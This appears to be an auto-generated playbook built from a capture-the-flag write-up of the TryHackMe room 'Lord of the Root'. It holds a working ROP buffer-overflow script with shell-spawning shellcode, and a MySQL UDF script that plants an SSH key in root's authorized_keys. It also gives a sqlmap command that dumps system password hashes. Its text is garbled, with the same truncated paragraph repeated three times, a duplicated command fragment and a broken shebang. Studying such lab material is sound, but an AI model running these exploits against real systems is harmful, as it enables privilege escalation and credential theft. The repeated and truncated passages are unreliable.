# Lord of the Root

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2C5A7A3886C0A5CF`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/lordoftheroot.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/lordoftheroot.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** TryHackMe
**Difficulty:** 

## Description

The author of this article is a genius: http://barrebas.github.io/blog/2015/10/04/lord-of-the-root/ (look at their ksavir write-up if you want to be humbled). They document two ways, specifically via MySql and the secret doors. I ignored the first because I thought (mistakingly) I had missed suid on mysql or sudo -l which I already know how to do. I hadn't, so I'll cover the mysql solution next, but the second technique they used was rop chains. Specifically, via removing the file to his/her own machine and using more advanced debugging tools, like GEF, they managed to find non-position independent points in the file, to jump to that and then to their shell code, and finally exploit it. The

## Concept

The author of this article is a genius: http://barrebas.github.io/blog/2015/10/04/lord-of-the-root/ (look at their ksavir write-up if you want to be humbled). They document two ways, specifically via MySql and the secret doors. I ignored the first because I thought (mistakingly) I had missed suid on mysql or sudo -l which I already know how to do. I hadn't, so I'll cover the mysql solution next, but the second technique they used was rop chains. Specifically, via removing the file to his/her own machine and using more advanced debugging tools, like GEF, they managed to find non-position independent points in the file, to jump to that and then to their shell code, and finally exploit it. The

## Objective

Reproduce the documented solution for Lord of the Root and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Method 1: ROP-chain buffer overflow
- Method 2: MySQL dumpfile
- Honourable mention - sqlmap hash dump

## Tools

sqlmap, python, gdb, file, hydra

## Phases

### analysis: Method 1: ROP-chain buffer overflow

The author of this article is a genius: http://barrebas.github.io/blog/2015/10/04/lord-of-the-root/ (look at their ksavir write-up if you want to be humbled). They document two ways, specifically via MySql and the secret doors. I ignored the first because I thought (mistakingly) I had missed suid on mysql or sudo -l which I already know how to do. I hadn't, so I'll cover the mysql solution next, but the second technique they used was rop chains. Specifically, via removing the file to his/her own

```python
import struct
def p(x):
  return struct.pack('<L', x)

def write(what, where):
  # strcpy(dest, src)
  # use strcpy+6 otherwise the address will contain a space, messes up argv
  # second address is pop2ret
  return p(0x8048326)+p(0x804850e)+p(where)+p(what)
  
z = ""
z += "A"*171
z += write(0x804852c, 0x8049330) # ff
z += write(0x8048366, 0x8049331) # e4 jmp esp
z += p(0x8049330)
# modified /bin/ash shellcode: http://shell-storm.org/shellcode/files/shellcode-547.php
z += "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68"
z += "\x2f\x62\x69\x6e\x89\xe3\x8d\x54\x24"
z += "\x08\x50\x53\x8d\x0c\x24\xb0\x0b\xcd"
z += "\x80\x31\xc0\xb0\x01\xcd\x80"

print z
```

### exfiltration: Method 2: MySQL dumpfile

This was a new technique that I haven't seen before, and one which I will need to remember. If mysql is running as root, and can use dumpfile or outfile, but at the same time is constrained in the directories it can reach, then you can sometimes add a udf module to mysql that allows it to break out of this jail and do things like add your public ssh key to root's auth keys list. This also came from the blog post in the previous entry. Essentially, you grab this extension: https://github.com/mysq

```bash
!/bin/bash

echo "SELECT 0x" > payload
cat lib_mysqludf_sys.so |xxd -p >> payload
echo " INTO DUMPFILE '/usr/lib/mysql/plugin/udf_exploit.so'; " >> payload
echo "DROP FUNCTION IF EXISTS sys_exec; " >> payload
echo "CREATE FUNCTION sys_exec RETURNS int SONAME 'udf_exploit.so'; " >> payload
echo "SELECT '" >> payload
cat ~/.ssh/id_rsa.pub >> payload
echo "' INTO OUTFILE \"/root/.ssh/authorized_keys\"; " >> payload
echo "SELECT sys_exec(\"chmod 600 /root/.ssh/authorized_keys\"); " >> payload

cat payload | tr -d '\n' > payload2
rm payload
mv payload2 payload

mysql -h 127.0.0.1 -P 13333 -u root -pcoolwater < payload
```

### exfiltration: Honourable mention - sqlmap hash dump

This writeup involved a different MySql exploit: https://alexandervoidstar.wordpress.com/2016/12/04/ctf-writeup-lord-of-the-root-1-0-1/ Specifically, they revealed something I didn't know, that sqlmap can also dump system hashes: sqlmap -o -u "http://{target_ip}:1337/978345210/index.php" --data="username=admin&password=<REDACTED_SECRET>" --method=POST --level=3 --threads=10 --dbms=MySQL --users --passwords method=POST --level=3 --threads=10 --dbms=MySQL --dump

Documented artifact:
This will get in addition to the passwords above, the system user and hashes for the machine, which can then potentially be cracked. It would allow access along, but might have allowed `su` on the box maybe.

## Method 3: Ubuntu exploit

This was the simplest. I didn't get it because I usually disdain Linux version exploits. They just feel...cheap. It was pointed out in the blog post from the previous article. Anyway, `uname -a` reveals this is Ubuntu 14 running a 3.something kernel. And searching exploit-db eventually reveals: https://www.exploit-db.com/exploits/39166

Downloading the raw c code, compiling it (no special flags required) and running it pops a root shell. Easy.

**Expected:** revealed something I didn't know, that sqlmap can also dump system hashes: sqlmap -o -u "http://192.

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/lordoftheroot.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/lordoftheroot.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
